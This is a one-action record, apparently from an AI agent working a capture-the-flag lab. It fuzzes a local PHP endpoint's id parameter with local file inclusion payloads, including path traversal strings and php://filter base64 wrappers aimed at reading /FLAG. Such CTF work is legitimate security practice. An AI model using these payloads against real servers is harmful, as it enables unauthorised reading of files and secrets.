# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":800,"max-requests":12,"regexp-match":"(?i)flag|\\{|[A-Za-z0-9+/]{20,}={0,2}","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["../FLAG","/FLAG","../../FLAG","../../../FLAG","../../../../FLAG","..\\FLAG","./FLAG","FLAG","....//....//....//....//FLAG","php://filter/read=convert.base64-encode/resource=/FLAG","php://filter/convert.base64-encode/resource=../FLAG","php://filter/read=convert.base64-encode/resource=FLAG"]}},"identifier":"lfi_without_php_ext"}
```

